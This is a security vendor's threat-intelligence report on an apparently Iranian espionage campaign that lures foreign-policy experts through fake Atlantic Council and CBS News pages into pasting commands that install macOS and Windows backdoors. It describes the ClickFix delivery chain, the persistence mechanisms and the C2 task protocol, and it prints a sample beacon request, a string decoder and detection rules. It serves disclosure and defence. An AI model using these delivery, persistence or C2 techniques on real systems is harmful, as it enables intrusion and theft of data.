# Iranian espionage campaign uses fake Atlantic Council and CBS News pages to stage macOS and Windows backdoors

iru.com · [read original ↗](https://www.iru.com/blog/randapp-iranian-espionage-campaign)

---

> **Context:** Corporate workstations running macOS are routinely targeted under the assumption that endpoint detection and default gatekeepers will halt unvetted binaries. Threat actors exploit this trust boundary by shifting delivery from drive-by downloads to user-assisted "ClickFix" social engineering, directing users to paste malicious commands straight into Terminal.

> **Mental Model:** Social engineering bridges the browser-to-shell sandbox boundary; NativeAOT compilation strips runtime intermediate language (IL) to neutralize standard decompilers and signature defenses.

### Key Terms Glossary
- **[Native AOT deployment overview - .NET](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot?wt.mc_id=DT-MVP-5005077):** An ahead-of-time compilation model that generates native architecture-specific binaries directly from C#, omitting the common intermediate language (CIL) bytecode and rendering traditional .NET decompilers (such as ILSpy) ineffective.
- **[Origin private file system - Web APIs](https://developer.mozilla.org/docs/Web/API/File_System_API/Origin_private_file_system#how_does_the_opfs_solve_such_problems):** A browser-isolated storage interface accessible via `navigator.storage.getDirectory()` that permits client-side web scripts to stage and manipulate local files without triggering standard browser download prompts.
- **ClickFix Delivery:** A social-engineering technique where a simulated CAPTCHA or Cloudflare challenge tricks a victim into copying a command string and manually executing it inside their system shell.
- **LaunchAgent Persistence:** A macOS persistence mechanism using user-level property lists in `~/Library/LaunchAgents/` to maintain execution across reboots and intervals without requiring administrative (`sudo`) privileges.
- **Base-100 Arithmetic Obfuscation:** A string-hiding technique where domain names and HTTP headers are encoded into arrays of 64-bit integers and reconstructed dynamically via modulo-100 division and character offsets.

### Introduction

![Iranian espionage campaign uses fake Atlantic Council and CBS News pages to stage macOS and Windows backdoors](https://www.iru.com/hubfs/Iru-Blog-Illo_10_2026_04.jpg)

On December 8, 2026, Iru's machine-learning malware classifier flagged a macOS application that 0 of 59 antivirus engines on VirusTotal detected as of December 10. Reversing it uncovered a backdoor we call **DotNetAgent**, and its infrastructure led us back to an Iranian espionage campaign whose first recorded delivery dates to July 2026.

### Executive summary

The campaign served DotNetAgent from a lookalike CBS News domain starting in July 2026 and a lookalike Atlantic Council meeting portal first recorded in August. The CBS News domain later hosted a fake guest-invitation form, and both lures centered on invitations to guests. The operator registered the domains, and we found no evidence that systems belonging to the Atlantic Council, CBS News, or the RAND Corporation were involved. We assess with high confidence that the campaign was built to reach think-tank fellows, former officials, and outside experts whom news outlets ask for comment.

The July and December infrastructure point to the same audience: each lure and command-and-control (C2) domain names a policy institution, a news outlet, or politics, while the download name RandApp borrows the RAND Corporation's name. Both lures mimic the meeting and guest-booking routines these experts follow in their work—routines that documented espionage campaigns have exploited since 2021. As of December 14, we have identified no recipients or victims, so this assessment describes whom the campaign was built to reach. We track this activity as the **RandApp campaign**.

The lookalike Atlantic Council portal shows a fake Cloudflare check that tells Mac visitors to paste a command into Terminal. The command downloads RandApp, which installs DotNetAgent as a LaunchAgent masquerading as an update checker and polls its C2 server for shell, download and upload tasks.

DotNetAgent is built with.NET NativeAOT, which compiles C# into a native Mach-O executable that holds no.NET intermediate language (IL). Standard.NET decompilers such as ILSpy work from IL, so they cannot open it, and analysts have to reverse it as native code. Check Point Research documented the same format in Windows modules from separate activity in July 2026.

The same lure sites serve Windows visitors a separate C++ backdoor, umpdc.dll. It shares no code with DotNetAgent and uses a different wire format, but its four C2 paths take the same four roles as DotNetAgent's (fetch a task, return command output, download a file, upload a file). That match suggests the operator built both clients against one server design.

We assess with high confidence that the four core domains, both lure sites and both backdoors form a single campaign cluster, based on download records, shared URL path tokens and a shared staging host. We assess with moderate confidence that the campaign has an Iran state nexus, because its targets, its invitation lures and its delivery tradecraft match documented Iranian espionage against the same community.

Security teams at think tanks, policy organizations and media outlets that work on Iran policy should treat a meeting or guest-booking page that asks visitors to paste a command into Terminal or the Windows Run box as malicious. An organization that finds DotNetAgent on a Mac should also check its Windows devices for the scheduled task, COM registration and `C:\ProgramData` files listed in Windows indicators.

### Key findings

- The operator served RandApp through a lookalike CBS News domain starting July 5, 2026, and through a meeting portal imitating the Atlantic Council starting August 13. A second domain imitating the Atlantic Council carried URLs with the Windows payload names in September and October.
- The lure page that VirusTotal stored on August 13, 2026, is a fake Cloudflare check that copies a Terminal command for Mac visitors and a Run-box command for Windows visitors. On Windows it stages four payload files in the browser's private file storage before the visitor pastes anything.
- Seven DotNetAgent files reached VirusTotal between July 5 and December 8, 2026: the universal file, arm64 slice and x86_64 slice of the July and December builds, plus a truncated copy of the July file. The December build's arm64 and x86_64 slices had 0 detections from 59 engines when we checked on December 10.
- DotNetAgent installs itself as `com.updatechecker.myrandapp`, a LaunchAgent with a StartInterval of 300 seconds whose plist the July and December builds drop byte for byte, and waits a random 60 to 120 seconds before each poll of its C2 server.
- DotNetAgent decodes its C2 domain and its HTTP headers from integer arrays at run time. From a cold start it falls back to four letter-prefixed names (`a` through `d`) per build, eight across the two builds, which were unregistered on December 11, 2026. A launch that reaches its C2 and later loses it moves on to `e` and later letters.
- Four core campaign domains, registered between February 17 and July 28, 2026, link in pairs through registration, parking, hosting, URL path and download records, set out under Attribution and confidence. Another lookalike Atlantic Council domain sits outside that set and shares the portal's host.
- The C2 can task the backdoor with three actions: a shell command run through `/bin/bash`, a file download to a path the operator names, and the upload of a file from the Mac. A test shell task ran in our lab and returned its output to `/edr/pathC/`.
- The Windows backdoor, umpdc.dll, is native C++ and shares no code with DotNetAgent, while its four C2 paths under `/scf/api/` take the same roles as DotNetAgent's four `/edr/` paths. Static analysis shows its stager setting up a COM hijack whose helper registers a scheduled task, and the task is configured to start a copy of DataExchangeHost.exe from the backdoor's folder at a 5-minute interval. The placement suggests DLL side-loading, which we did not confirm.

### Threat actor profile

The RandApp campaign is our name for the cluster behind DotNetAgent and its lure sites, taken from RandApp, the macOS download those sites serve. We track it as an uncategorized cluster, and Attribution and confidence sets out its Iran nexus.

| Field | Value |
| --- | --- |
| Lure brands | Imitated Atlantic Council meeting portal and CBS News guest-invitation form; RAND Corporation name borrowed for the file and the July C2 domain |
| Delivery | On the stored Atlantic Council portal, a fake Cloudflare check that copies a Terminal or Run-box command to the clipboard; Windows payloads staged in browser storage |
| Payload | DotNetAgent, a C# backdoor compiled with.NET NativeAOT for arm64 (ad-hoc signed) and x86_64 (unsigned); umpdc.dll, a native C++ backdoor, for Windows |
| Persistence | LaunchAgent `com.updatechecker.myrandapp` that masquerades as an update checker; on Windows, a COM hijack that registers the scheduled task "Check System Updates", which starts a copy of DataExchangeHost.exe beside umpdc.dll every 5 minutes |
| C2 | HTTPS polling with Windows Firefox 120 headers, letter-prefixed fallback domains, shell, download and upload tasks; on Windows, four `/scf/api/` paths with the same roles and a different wire format |
| Infrastructure habits | Lure and C2 domains linked in pairs by a shared registrar and parking IP, a shared staging host, and shared URL path tokens (`/vfffv/`, `/scf/api/`) |
| Active period | February 2026 (first domain registered) to December 2026; first recorded delivery July 5, 2026 |
| Targets | Lures address think-tank researchers and outside experts in the US foreign-policy community, likely built to reach Mac users |

### Attribution and confidence

We assess the campaign cluster at high confidence and its Iran state nexus at moderate confidence. The diagram below maps the links between the four core campaign domains, and Infrastructure gives their dates.

![RandApp campaign infrastructure and payload links](https://www.iru.com/hs-fs/hubfs/randapp-figure-1.png?width=1050&height=591&name=randapp-figure-1.png)

*Figure 1. Pairwise registration, parking, hosting and path links across the four core campaign domains, and the C2 domain each RandApp build contacted in VirusTotal's sandbox.*

`cbsnews[.]date` moved to the July C2 domain's staging host, and both domains carry the `/vfffv/` path token. VirusTotal URL records show the same `/scf/api/` path family on both C2 domains, and the RandApp build served from the `atlanticcouncil[.]co` portal contacts the December C2 domain. One lure page serves both the Mac and Windows chains, which places both backdoors in the cluster. The matching roles of their C2 paths (Windows counterpart) point to one operator. `cbsnews[.]date` and the December C2 domain also share a registrar and a parking IP, which is weak support on its own because parking services assign the same IP to many new domains.

We assess with moderate confidence that the operator runs the campaign for espionage, because the backdoor persists, identifies each host and moves files on command, and the lures target foreign-policy specialists rather than finance staff.

The Iran nexus rests on three published patterns that this campaign matches. Proofpoint and Mandiant have documented Iranian groups sending foreign-policy experts fake event and meeting invitations in the name of academics, think-tank fellows and journalists since at least 2021, and in a 2023 case Proofpoint saw one group follow up with a macOS backdoor when a US think-tank expert turned out to use a Mac. Proofpoint documented an Iranian state-aligned group using clipboard-prompt delivery in late 2024, and Check Point Research documented NativeAOT builds from an Iran-linked actor in July 2026. Each report covers separate activity, and we name no group for this one.

Third-party threat intelligence enrichment attributes this campaign to an Iranian state-sponsored cluster; the moderate judgment rests on our own evidence, and we did not use that attribution to raise its confidence level.

### Timeline

The timeline opens with the July C2 domain's registration on February 17, 2026. `cbsnews[.]date` followed on May 20, and the December C2 domain was re-registered on June 8. VirusTotal first recorded a RandApp build, downloaded from `cbsnews[.]date`, on July 5, and `atlanticcouncil[.]co` was re-registered on July 28. VirusTotal stored the lookalike Atlantic Council portal on August 13. A second lookalike Atlantic Council domain followed in September (Delivery), and the December C2 domain moved to shared hosting on September 22. Iru's classifier flagged the December build on December 8.

![RandApp campaign timeline](https://www.iru.com/hs-fs/hubfs/randapp-figure-2.png?width=1050&height=591&name=randapp-figure-2.png)

*Figure 2. RandApp campaign timeline, February 17 to December 8, 2026.*

### Delivery

The RandApp campaign uses two invitation themes on lookalike sites. A meeting portal on a subdomain of `atlanticcouncil[.]co`, a domain the operator registered, carries the Atlantic Council's name, and VirusTotal links the universal RandApp build (17,334,136 bytes) to its `/RandApp` URL, first recorded on August 13, 2026; the file itself first reached VirusTotal on December 8. A page on `cbsnews[.]date` at `/communication/Guest-Invitation-Form/` imitates a guest-invitation form of the kind news programs send to outside experts, and the same domain served an earlier RandApp build from `/tgv/` in July 2026. Another domain imitating the Atlantic Council, listed in the Network table, resolved to the portal's host from September 1, and VirusTotal recorded URLs with the Windows payload names on it from September 22 to October 28.

The lookalike Atlantic Council portal serves a copy of a Cloudflare challenge page titled "Just a moment...". The page follows the ClickFix pattern, in which a fake verification step tells the visitor to paste and run a command that the page has copied to the clipboard. VirusTotal stored the page in August 2026, and its script runs the whole delivery:

- It reads `navigator.platform` and picks a Windows or a Mac branch.
- On Windows, it downloads `file2.t`, `aa.b`, `comdll.b` and `wsmsvc.b` and writes them into the site's private file storage through `navigator.storage.getDirectory()`.
- A click on the "I'm not a robot" box copies a command to the clipboard and shows the paste steps: Command+Space, Terminal, Command+V and Return on a Mac; Windows+R, Ctrl+V and Enter on Windows.
- On a Mac, the clipboard holds a curl command that saves RandApp as `~/app`, runs `chmod +x ~/app` and `~/app`, and then requests `/setvfied/mac` on port 7443. The Windows command finds the stored file that begins with `#target file`, copies it to `t.ps1` and runs it in PowerShell.
- The Verify button asks `:7443/isvfied/` whether the command ran and then sends the visitor to a calendar page on port 3443.

![Excerpt of the RandApp lure page script](https://www.iru.com/hs-fs/hubfs/randapp-figure-3.png?width=1050&height=443&name=randapp-figure-3.png)

*Figure 3. Excerpt of the lure page script. It picks a branch from the platform, stores the four Windows files in the browser's private storage, and copies a per-OS command when the visitor clicks the checkbox.*

The pasted command sends the `setvfied` request only after `~/app` runs. That request likely reports the install to the server. The servers answer scanner requests for the lure paths, payload names and C2 paths alike with the same 3,002-byte Chrome dinosaur image.

### Execution and persistence

DotNetAgent is C# compiled with.NET NativeAOT. Its `__managedcode` section holds the native code compiled from the program's C# methods. The runtime components the program needs are linked into the same executable, and the device needs no separate runtime install.

On launch in our lab, DotNetAgent installed itself in five steps:

- Ran `/bin/launchctl list` to check whether it was already installed.
- Copied itself into an update-checker folder under Application Support as `myrandapp`.
- Ran `chmod +x` on the copy.
- Wrote a LaunchAgent plist that sets RunAtLoad and a StartInterval of 300 seconds and sends output to `/tmp/updatechecker.out`.
- Loaded the plist with `/bin/launchctl load`.

launchd started the installed copy, which kept running after the original process exited. The status strings the backdoor prints, such as `install success` and `service installed before`, read as console output meant for the operator during testing.

![Process and file events from the lab run of DotNetAgent](https://www.iru.com/hs-fs/hubfs/randapp-figure-4.png?width=1050&height=348&name=randapp-figure-4.png)

*Figure 4. Process and file events from our lab run of the arm64 slice.*

> **Analyst Notes (Under the Hood):**
>
> * **Implicit assumption / prerequisite:** Compiling C# via `.NET NativeAOT` embeds the core managed runtime directly into the final PE/Mach-O binary, removing the target host's dependency on the .NET runtime (such as `dotnet` or `libcoreclr.dylib`) [Native AOT deployment overview - .NET](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot?wt.mc_id=DT-MVP-5005077). This bypasses traditional execution guards that inspect host-level runtime installations (general reasoning, verify).
> * **Human artifact / failure mode:** Hardcoded operational status strings like `install success` written to standard output (`/tmp/updatechecker.out`) are a legacy debugging artifact. In professional triage, checking non-standard output redirections in `/tmp/` or inspecting plist `StandardOutPath` keys frequently uncovers staging errors left behind by hurried operators (general reasoning, verify).
> * **Mutable vs. invariant:** While the file name (`myrandapp`) and plist labels can be randomized per campaign, the structural reliance on `launchctl` combined with short-interval polling (`StartInterval` of 300 seconds) remains invariant across variants. Monitoring for user-space LaunchAgents created outside of standard app bundles (`~/Library/LaunchAgents/`) provides a durable detection vector regardless of binary obfuscation (general reasoning, verify).

### Command and control

DotNetAgent waits before each poll of its C2 server and sends task results without that wait. A delay routine draws the wait from a random number between 60 and 120 seconds, and a debug flag in the code skips the wait and turns on console logging. In our lab the first C2 lookup came about 110 seconds after launch.

The backdoor stores its C2 domain and its HTTP headers as arrays of 64-bit integers. A decoding routine reads each integer in base 100 from the lowest digit, drops digits below 2, and adds 30 to each remaining digit to get a character. The integers `0x1af36f06ff96e2`, `0x25904efaf400939` and `0xc2dd9` decode to the December C2 domain in the Network table, and 15 more arrays decode to the header names and values of the beacon, from User-Agent to Cookie. A string scan of the file finds neither the C2 domain nor the Firefox User-Agent for that reason. The cookie value `xyt` and the path fragments `/edr`, `/pathG/`, `/pathC/`, `/pathD/` and `/pathU/` are ordinary string literals rather than integer arrays. NativeAOT stores them in compressed data that a plain string scan does not read, and we recovered them by rehydrating that data. The Python below reproduces that routine, and run on the integer arrays of a new build it returns that build's C2 domain.

```python
def decode(values):
    out = ""
    for v in values:
        while v:
            v, d = divmod(v, 100)
            if d >= 2:
                out += chr(d + 30)
    return out

# decode([0x1af36f06ff96e2, 0x25904efaf400939, 0xc2dd9]) returns the December C2 domain
```

The backdoor builds the base URL from the HTTPS scheme, an optional prefix letter, the decoded domain and `/edr`. Each poll that gets no reply moves the backdoor to the next letter, so from a cold start with no answers one launch tries the base name and then the `a`, `b`, `c` and `d` names before it stops after five failures in a row. A good reply resets the failure count but not the letter, so a launch that reaches its C2 and later loses it moves on to `e` and later letters. In our lab, with the C2 name unresolved, it queried the `a` and `b` names before the run ended. On December 11, 2026, the Verisign and Public Interest Registry lookup services listed all eight fallback names of the two builds as unregistered.

We reversed the July build's arm64 slice the same way. It matches the December build in each part we compared (the fallback formula and five-failure cap, the 60- to 120-second wait, the task types, the reply fields `id`, `t`, `c` and `dp`, and the 15 encoded header strings), and its encoded domain decodes to the July C2 domain in the Network table.

The polling client sets its own certificate validation callback, and in our lab it completed a TLS handshake with a self-signed certificate that the guest did not trust. Against that listener it sent this request:

```text
GET /edr/pathG/amnaaesVrulMciediMngditaahn HTTP/1.1
Host: politicsurvey[.]com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/120.0
Accept: application/json, text/plain, */*
Accept-Language: en-US, en; q=0.5
Connection: keep-alive
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Cookie: xyt
```

The path segment is a host identifier built by reordering the letters and digits of the current user and host names. Its length varies by device and came to 27 characters on ours. The Sec-Fetch headers and the JSON Accept value copy what a browser sends for a script's background request.

The User-Agent claims Firefox 120 on Windows 10, a release Mozilla shipped in November 2023, and pairs `Firefox/120.0` with `rv:109.0`. Mozilla held that token at 109.0 only for Firefox 110 through 119, and Firefox 120 reports `rv:120.0`. The header matches no stock browser and reads as an older header with only the version number changed.

The beacon path sits apart from the paths recorded on the campaign's C2 domains. VirusTotal URL records for the December C2 domain from September and October 2026 show `/scf/api/str/`, `/scf/api/relay/`, `/scf/api/dtf/` and `/scf/api/ut_cf/`, and the July C2 domain answered on `/scf/api/relay/pi`. Those paths match the four paths of the Windows backdoor described under Windows counterpart, whose analyzed copy polls the July C2 domain, and we hold no client that polls them on the December C2 domain. The `/edr/` paths appear in zero VirusTotal URL records.

### Infrastructure

`cbsnews[.]date` (parked three days after registration) and the December C2 domain (registered anew after unrelated owners between 2015 and 2023, parked the next day) went to the same registrar and sat on the same parking IP for their first days. The July C2 domain has used the staging host since February 20, 2026, and `cbsnews[.]date` moved onto that host on June 17. Both domains carry the `/vfffv/` path token, recorded on July 5 and July 28. The December C2 domain moved to its first dedicated host on June 20 and to a shared host that also serves unrelated sites on September 22, the day `/scf/api/` paths were first recorded on it. `atlanticcouncil[.]co` had an earlier registration dating to 2017, and the lookalike Atlantic Council portal runs on a separate host.

### Victimology

The lookalike Atlantic Council meeting portal and the fake CBS News Guest-Invitation-Form page address people those institutions would plausibly invite: think-tank fellows, academics, former officials and foreign-policy commentators. The RandApp file name and the July C2 domain both borrow the RAND Corporation's name, which points at the same community. The operator built a universal macOS binary and a per-OS delivery path, so the lures were likely designed to work for Mac users in that community. We identified no confirmed recipients or victims.

We assess with high confidence that the RandApp campaign targets the US foreign-policy community and the outside experts around it, because the lure and C2 domains of both builds name a policy institution, a news outlet or politics, and the lures copy the meeting and guest-booking routine of invited experts.

### Command protocol

We recovered the reply format from the backdoor's task loop and tested it in four lab runs, in each of which our listener answered three polls with one task of each type. The C2 answers the poll on `/edr/pathG/` plus the host identifier with a JSON object of five fields, parsed through a source-generated JSON type.

| Field | Meaning |
| --- | --- |
| `id` | Task identifier, added to the result path |
| `t` | Task type: `c`, `d` or `u` |
| `c` | Shell command for a `c` task |
| `dp` | Local path for a downloaded file in a `d` task |
| `up` | Local path of the file to send in a `u` task |

| Task type | Action | Task path |
| --- | --- | --- |
| `c` | Runs the command with `/bin/bash -c`, waits up to 120 seconds, and sends the command output (or `Timeout`) in a JSON `message` field | `/edr/pathC/` host ID `/` task ID |
| `d` | Downloads a file from the C2 and writes it to `dp` | `/edr/pathD/` host ID `/` task ID |
| `u` | Uploads the file at `up` as the multipart form field `file` | `/edr/pathU/` host ID `/` task ID |

In one lab run, a reply of `{}` was followed by no further request in the remaining 330 seconds.

In our lab, DotNetAgent ran the shell task `id; sw_vers; pwd` and sent its output within the same second in a POST to `/edr/pathC/`, with the poll's Firefox headers and cookie. File transfers use a different client. The download and upload routines each build a default.NET client that applies.NET's standard certificate validation and sends only.NET's default headers. Against a C2 with a publicly trusted certificate, a transfer would carry those default headers in place of the Firefox set.

![Lab listener log of the DotNetAgent shell task test](https://www.iru.com/hs-fs/hubfs/randapp-figure-5.png?width=1050&height=558&name=randapp-figure-5.png)

*Figure 5. Our lab listener's log of the shell task test. DotNetAgent polled, received task 11, and posted the command output within the same second.*

### Windows counterpart

The lure page and the `/tgv/` folder on `cbsnews[.]date` also serve a Windows chain. We examined its stager, COM handler (comdll.dll), task definition and backdoor statically on our lab host and did not run them. VirusTotal sandbox runs show the backdoor resolving the July C2 domain and connecting to its staging IP on port 443.

The pasted Windows command copies the stager, file2.t, from Chrome's File System folder, where Chrome keeps the site's private file storage, to `t.ps1` in the user profile and runs it in PowerShell. The lookalike Atlantic Council page fetches a file named `wsmsvc.b` in the backdoor's slot, and `cbsnews[.]date` hosted a URL named `umpdc.b`. `wsmsvc.b` likely carries umpdc.dll too, because the stager picks the backdoor out by its 355,840-byte size. The match rests on size alone, since VirusTotal holds no copy of `wsmsvc.b`. The stager prints `Verifying...` and installs the backdoor in five steps:

- Finds the other three stored files by their exact sizes, 231,936, 1,049 and 355,840 bytes, and decodes them with the XOR key `0x51`.
- Writes them to `C:\ProgramData` as `comdll.dll`, `aa.xml` and `umpdc.dll`.
- Copies the Windows program DataExchangeHost.exe into the same folder.
- Registers comdll.dll as the in-process COM server for CLSID `{58FB76B9-AC85-4E55-AC04-427593B1D060}`, the Certificate Services Client task handler, which public documentation says a Windows scheduled task loads at user logon.
- Requests `/vfffv/setvfied/win` on the July C2 domain, which reports the install to the server.

At the next logon, that task would load comdll.dll in place of the legitimate handler, dimsjob.dll. comdll.dll connects to Task Scheduler and registers a task from a file it reads; we did not trace which file it opens. aa.xml, which the stager writes beside it, is a task definition named "Check System Updates" that starts `C:\ProgramData\DataExchangeHost.exe` and repeats at a 5-minute interval. umpdc.dll starts its backdoor thread as soon as a process loads it. DataExchangeHost.exe's static import table lists neither umpdc.dll nor powrprof.dll, and umpdc.dll exports no functions. We did not check delay-loaded imports or loads through other system libraries. The placement suggests DLL side-loading, but we did not confirm that the copy loads umpdc.dll. The task definition carries a start date of January 13, 2026, five weeks before the first campaign domain was registered.

![Excerpt of the Windows stager file2.t](https://www.iru.com/hs-fs/hubfs/randapp-figure-6.png?width=1050&height=955&name=randapp-figure-6.png)

*Figure 6. Excerpt of the Windows stager file2.t, showing the XOR key 0x51, the size match, the File System search path, the COM registration and the final request to the July C2 domain.*

umpdc.dll is a 355,840-byte DLL built with Microsoft's C++ compiler, with no.NET runtime inside. It writes its strings as runs of three-digit ASCII codes, so `relay` appears as `114101108097121`, and it resolves most WinHTTP functions at run time. The backdoor polls `/scf/api/relay/` on the July C2 domain and runs a returned command through `cmd.exe /c` with `2>&1` appended. Command output goes back to `/scf/api/str/`, and commands that begin with `dt` or `ut`, with `$:$` as a separator, move files through `/scf/api/dtf/` and `/scf/api/ut_cf/`. The process exits after one poll cycle. If the task's copy of DataExchangeHost.exe loads umpdc.dll, each 5-minute run gives the backdoor one more poll.

| Stage | macOS backdoor (DotNetAgent) | Windows backdoor (umpdc.dll) |
| --- | --- | --- |
| Delivery | Pasted Terminal command downloads and runs RandApp | Lure page stages four encoded files in browser storage; pasted command runs a PowerShell stager |
| Build | C# compiled with.NET NativeAOT | Native C++ DLL |
| Persistence | LaunchAgent `com.updatechecker.myrandapp`, 300-second interval | COM hijack and scheduled task "Check System Updates" at a 5-minute interval; loading of umpdc.dll not confirmed |
| Fetch a task | `/edr/pathG/` | `/scf/api/relay/` |
| Return command output | `/edr/pathC/` | `/scf/api/str/` |
| Download a file to the device | `/edr/pathD/` | `/scf/api/dtf/` |
| Upload a file from the device | `/edr/pathU/` | `/scf/api/ut_cf/` |

The two backdoors share no code, and their wire formats differ. What matches is the role of each C2 path, which suggests one server design that we have not observed directly. They differ in language, in their JSON field names (`t`, `c`, `dp` and `up` on macOS against `ct`, `fc` and `file` on Windows) and in how a task names its type. umpdc.dll sends its requests with a shortened Chrome User-Agent where DotNetAgent sends Firefox headers, and it opens and closes an unused WinHTTP session named `YourApp/1.0`. The code shows no sign that either client was ported from the other.

### Analysis

The backdoor's design points to an operator that wants standing access to a policy expert's Mac. It has no built-in collection routine; what it collects depends on the tasks the operator sends. When the LaunchAgent loads, launchd starts the backdoor. If it exits, the 300-second StartInterval lets launchd start it again at the next interval. Apple's launchd documentation notes that intervals missed while the Mac is asleep do not trigger catch-up launches. While running, the backdoor polls for shell commands and file-transfer tasks.

DotNetAgent's build and network disguise give file scanners and network monitors few indicators to detect. The NativeAOT build keeps its C2 address out of a string scan (Command and control), and its beacon uses the headers of a Windows Firefox session requesting JSON. Endpoint telemetry still records the install sequence (Execution and persistence).

We assess with moderate confidence that the campaign collects on how Washington and the experts around it read and shape policy toward Iran during the 2026 Iran war. An Iranian service at war with the US needs negotiating limits, readings of the blockade, the military and nuclear scenarios under study, and a map of which experts officials consult. Think-tank fellows, former officials and outside experts keep that material on systems outside government networks.

The campaign's infrastructure tracks the war calendar. The July C2 domain was registered on February 17, 2026, eleven days before US and Israeli strikes began. `cbsnews[.]date` followed on May 20, while a US naval blockade of Iranian ports and a ceasefire were both in force, and VirusTotal first saw a RandApp build on July 5, three days before the ceasefire collapsed. News desks and think tanks seek out Iran experts during a war, so a fake guest form or meeting link would arrive among genuine requests. The dates show when infrastructure appeared, not when targets were approached.

The lures fit this requirement without naming Iran. A guest-booking form and a meeting invitation copy the working routine of the people who inform Iran policy, and Atlantic Council, CBS News and RAND branding reaches them along with experts on other subjects. Broader foreign-policy collection and counter-dissident work would also serve an Iranian sponsor, so they belong to the same set of requirements rather than competing with it, and the lures, which address policy experts and news-desk guests rather than diaspora writers or activists, put the weight on policy. Three observations would sharpen the requirement or move it:

- Tasking recovered from a real `/edr/pathG/` exchange would show whether the operator pulls documents, mail stores or browser sessions.
- A confirmed victim's role would show whether staff, fellows, outside contributors or journalists sit at the center of the target list.
- A lure that names an Iran topic or imitates a Qatari, Pakistani or Gulf institution would raise the requirement above moderate, while lures aimed at diaspora writers would shift it toward counter-dissident collection.

The build itself shows how the developer works. Microsoft documents that NativeAOT does not compile across operating systems. The July and December builds shipped as universal arm64 and x86_64 files, which most likely places the build on macOS: a Mac, a macOS virtual machine or a hosted macOS build runner. NativeAOT also rules out loading new.NET code at run time, which fits a task list that stops at shell, download and upload; the operator would extend DotNetAgent with files sent through those tasks or with new builds. The PublishAot setting supplies most of DotNetAgent's resistance to analysis, and the developer left in much of what an analyst needs: console strings such as `install success`, a debug flag, and an encoding that a few lines of script reverse. The network code shows the same unevenness, with polls and file transfers on different HTTP clients (Command protocol).

Between July and December 2026 the operator added a second lure brand and moved to a new C2 domain, while the July and December builds dropped the same LaunchAgent plist byte for byte. We assess with low confidence that the operator will rotate lure brands and C2 domains again while keeping the install sequence. That sequence runs before the first C2 lookup and leaves `com.updatechecker.myrandapp.plist` on disk, and it gives a defender the weak point to act on.

### Detection

The proxy and web gateway items need a TLS-inspecting proxy or endpoint telemetry that records HTTP requests, because DNS, flow and CONNECT logs do not show paths, headers or cookies. Treat a path or User-Agent match without a campaign host from the Network table as a hunt signal.

- **Endpoint process telemetry:** an unsigned or ad-hoc signed Mach-O under the user's home folder, written in the previous few minutes by curl or a browser, that runs `launchctl list`, copies itself into `~/Library/Application Support/`, runs `chmod +x` on the copy, and runs `launchctl load` on a new plist, joined on the same device and process lineage within 60 seconds.
- **macOS process telemetry:** within one Terminal shell session and 5 minutes, `curl -o /Users/*/app` against a host in the Network table, then `chmod +x` and execution of the same path (T1204.004). The shell expands `~` before it runs each command. Process records therefore show the expanded home path. Without the host match, the sequence also fits ordinary install scripts.
- **File telemetry:** creation of `/Users/*/Library/LaunchAgents/com.updatechecker.myrandapp.plist` or the `updatecheckerApp` folder, and writes to `/tmp/updatechecker.out`.
- **DNS telemetry:** lookups for the C2 domains in the Network table, including the `a` through `d` fallback names and other single-letter prefixes of the two C2 domains (T1008).
- **Domain registration monitoring:** a new registration of any of the eight `a` through `d` fallback names in the Network table. Treat it as a lead to corroborate, because a researcher or an unrelated party could register a name first.
- **Proxy telemetry:** HTTPS requests to `/edr/pathG/`, `/edr/pathC/`, `/edr/pathD/` or `/edr/pathU/` followed by a variable-length alphanumeric host identifier, plus a `/` task ID segment on `pathC`, `pathD` and `pathU`. From the code, file transfers on `/edr/pathD/` and `/edr/pathU/` would carry.NET's default headers in place of the Firefox set the polls use.
- **Proxy telemetry:** HTTPS requests from a macOS device, joined to device inventory by source address or user, that carry a Windows Firefox 120 User-Agent. The header pairs `Firefox/120.0` with `rv:109.0`, a combination stock Firefox does not send, so it stays a signal if the operator drops the static `Cookie: xyt` header and moves off `/edr/pathG/`.
- **Mail and web gateway logs:** links to the lure URLs in the Network table, including the `/RandApp` download path and the Guest-Invitation-Form page (T1566.002).
- **Windows proxy telemetry:** HTTPS requests to `/scf/api/relay/`, `/scf/api/str/`, `/scf/api/dtf/`, `/scf/api/ut_cf/` or `/vfffv/setvfied/win`, and requests whose User-Agent is the shortened Chrome string ending at `AppleWebKit/537.36`, matched on the whole value because the standard Windows Chrome User-Agent opens with it.
- **Windows endpoint telemetry:** cmd.exe or PowerShell reading files from the File System folder of a Chrome profile; a `t.ps1` in the user profile; DLLs written to `C:\ProgramData`; and a copy of DataExchangeHost.exe outside System32. Each matches legitimate software on its own, so pair it with a campaign path from Windows indicators, such as `C:\ProgramData\comdll.dll`.
- **Windows persistence telemetry:** a new `HKCU\Software\Classes\CLSID\{58FB76B9-AC85-4E55-AC04-427593B1D060}\InprocServer32` value pointing to any DLL, in this campaign `C:\ProgramData\comdll.dll` (T1546.015) and a scheduled task named "Check System Updates" that runs from `C:\ProgramData` (T1053.005).

### Hardening

- Block unsigned and ad-hoc signed executables from running out of user-writable paths such as `~/app` and `~/Library/Application Support/`, through an Endpoint Security binary authorization tool in an enforcing mode, such as Santa in Lockdown mode, or an MDM-enforced execution policy. This is the control that stops the pasted command's download from running (T1204.004, M1038).
- Keep Gatekeeper's notarization requirement on managed Mac computers as defense in depth (M1038). It does not stop this chain: per Apple's documentation, a file fetched with curl carries no `com.apple.quarantine` attribute, so Gatekeeper does not assess it, and the ad-hoc signed arm64 build ran on macOS 15.7.7 in our lab.
- Alert on new plists in `~/Library/LaunchAgents` on high-risk users' devices, or limit which processes may write there with a file access authorization tool such as Santa's file access rules (T1543.001, M1022).
- Brief staff who accept speaking and meeting invitations to confirm an unexpected booking or meeting request through a contact they already know, and to treat a verification page that asks them to download or paste anything as a lure (T1566.002, M1017).

### Sample details

| Field | arm64 slice | x86_64 slice |
| --- | --- | --- |
| SHA-256 | `8a21ce8b7448f7fae8e1a4122b581d1c0f91952f32c3c83a313fe9123b139930` | Slice of the universal build `afa276e9` listed under Related files |
| Size (bytes) | 8,699,768 | 8,624,584 |
| Signing | ad-hoc (no team identifier) | unsigned |
| First submitted | 2026-12-08 | 2026-12-08 |
| Detections | 0 of 59 (2026-12-10) | 0 of 59 (2026-12-10) |
| Analysis | Run in our lab and reversed | VirusTotal sandbox only; not reversed |

